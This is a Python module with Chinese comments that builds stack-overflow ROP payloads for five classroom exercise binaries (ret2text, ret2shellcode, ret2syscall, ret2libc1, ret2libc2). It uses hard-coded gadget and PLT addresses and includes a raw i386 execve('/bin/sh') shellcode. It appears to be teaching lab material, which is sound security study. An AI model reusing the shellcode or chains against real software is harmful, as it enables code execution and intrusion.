#!/usr/bin/env python3
"""EX2A 五个课堂 ROP 样本的 payload 定义（仅依赖 Python 标准库）.

地址来自仓库内原始 ELF 的反汇编、.rel.plt 与字节检查，不是从其他
编译版本照抄。ret2libc2 的 system/gets 地址、ret2syscall 的 gadget
地址均与课堂讲义一致；ret2syscall 的原始文件在归档中名为 rop。
"""
from __future__ import annotations

import struct


def p32(value: int) -> bytes:
    return struct.pack("<I", value & 0xFFFFFFFF)


# 五个 main 都先 push ebp，再 leave; ret。局部缓冲区位于 [esp+0x1c]，
# 其首地址到保存的 EBP 为 0x6c，到返回地址为 0x6c + 4 = 0x70 (112)。
OFFSET = 0x6C + 4

# ---------------------------------------------------------------- ret2text
RET2TEXT_TARGET = "ret2text/ret2text"
RET2TEXT_SYSTEM_CALL_SITE = 0x0804863A  # mov dword ptr [esp], 0x8048763; call system@plt
RET2TEXT_BINSH = 0x08048763


def build_ret2text() -> bytes:
    """跳过 secure() 的随机数判定，从 mov [esp], "/bin/sh" 处进入."""
    return b"A" * OFFSET + p32(RET2TEXT_SYSTEM_CALL_SITE)


# ----------------------------------------------------------- ret2shellcode
RET2SHELLCODE_TARGET = "ret2shellcode/ret2shellcode"
RET2SHELLCODE_BUF2 = 0x0804A080

# 25 字节、不含 NUL 与换行的 Linux i386 execve("/bin/sh", {"/bin/sh"}, NULL).
# 机器码由 Keystone 5.0.9 对 scripts 中的等价汇编生成；双斜线 // 是合法路径.
SHELLCODE = bytes.fromhex(
    "31c050682f2f7368682f62696e89e3505389e131d2b00bcd80"
)


def build_ret2shellcode() -> bytes:
    """把 shellcode 放在首部，strncpy 会将它复制到可执行的 .bss buf2."""
    assert len(SHELLCODE) == 25 and all(b not in (0, 10) for b in SHELLCODE)
    return SHELLCODE.ljust(OFFSET, b"A") + p32(RET2SHELLCODE_BUF2)


# -------------------------------------------------------------- ret2syscall
RET2SYSCALL_TARGET = "ret2syscall/rop"
RET2SYSCALL_POP_EAX_RET = 0x080BB196
RET2SYSCALL_POP_ECX_EBX_RET = 0x0806EB91
RET2SYSCALL_POP_EDX_RET = 0x0806EB6A
RET2SYSCALL_INT80 = 0x08049421
RET2SYSCALL_BINSH = 0x080BE408


def build_ret2syscall() -> bytes:
    """eax=11, ebx="/bin/sh", ecx=edx=0, 然后 int 0x80."""
    return b"".join(
        [
            b"A" * OFFSET,
            p32(RET2SYSCALL_POP_EAX_RET), p32(0xB),
            p32(RET2SYSCALL_POP_ECX_EBX_RET), p32(0), p32(RET2SYSCALL_BINSH),
            p32(RET2SYSCALL_POP_EDX_RET), p32(0),
            p32(RET2SYSCALL_INT80),
        ]
    )


# --------------------------------------------------------------- ret2libc1
RET2LIBC1_TARGET = "ret2libc1/ret2libc1"
RET2LIBC1_SYSTEM_PLT = 0x08048460
RET2LIBC1_BINSH = 0x08048720
RET2LIBC1_RET = 0x08048558  # register_tm_clones 区域内的单字节 c3 (ret)
RET2LIBC1_PLACEHOLDER = 0xCCCCCCCC


def build_ret2libc1(extra_ret: bool = False) -> bytes:
    """ret 到 system@plt；[esp] 是占位返回地址，[esp+4] 是 "/bin/sh".

    extra_ret=False 是讲义第 47 页的原始布局。extra_ret=True 在
    system@plt 之前多放一个 ret，作为课堂之外的栈布局对照；两种布局
    均在所列 Qiling/glibc 2.27 环境中通过，但不据此推断其他 libc 版本。
    """
    head = b"A" * OFFSET
    if extra_ret:
        head += p32(RET2LIBC1_RET)
    return head + p32(RET2LIBC1_SYSTEM_PLT) + p32(RET2LIBC1_PLACEHOLDER) + p32(RET2LIBC1_BINSH)


# --------------------------------------------------------------- ret2libc2
RET2LIBC2_TARGET = "ret2libc2/ret2libc2"
RET2LIBC2_GETS_PLT = 0x08048460
RET2LIBC2_SYSTEM_PLT = 0x08048490
RET2LIBC2_POP_EBX_RET = 0x0804843D  # _init 尾声中的 pop ebx; ret
RET2LIBC2_BUF2 = 0x0804A080


def build_ret2libc2(variant: str = "pop") -> bytes:
    """讲义第 54 页方案 (pop ebx 平衡栈) 与第 57 页方案 (直接占位).

    两条链的第一次 gets 都读取本 payload；第二次 gets 再读取一行
    b"/bin/sh"，把它写入 .bss 的 buf2，随后以 buf2 为参数执行 system。
    """
    if variant == "pop":
        return b"".join(
            [
                b"a" * OFFSET,
                p32(RET2LIBC2_GETS_PLT),
                p32(RET2LIBC2_POP_EBX_RET), p32(RET2LIBC2_BUF2),
                p32(RET2LIBC2_SYSTEM_PLT), p32(0xDEADBEEF), p32(RET2LIBC2_BUF2),
            ]
        )
    if variant == "direct":
        return b"".join(
            [
                b"A" * OFFSET,
                p32(RET2LIBC2_GETS_PLT),
                p32(RET2LIBC2_SYSTEM_PLT), p32(RET2LIBC2_BUF2), p32(RET2LIBC2_BUF2),
            ]
        )
    raise ValueError("variant must be 'pop' or 'direct'")


if __name__ == "__main__":
    for name, payload in [
        ("ret2text", build_ret2text()),
        ("ret2shellcode", build_ret2shellcode()),
        ("ret2syscall", build_ret2syscall()),
        ("ret2libc1", build_ret2libc1()),
        ("ret2libc1(extra ret)", build_ret2libc1(True)),
        ("ret2libc2(pop)", build_ret2libc2("pop")),
        ("ret2libc2(direct)", build_ret2libc2("direct")),
    ]:
        print(f"{name:22s} len={len(payload):3d}  sha256={__import__('hashlib').sha256(payload).hexdigest()}")
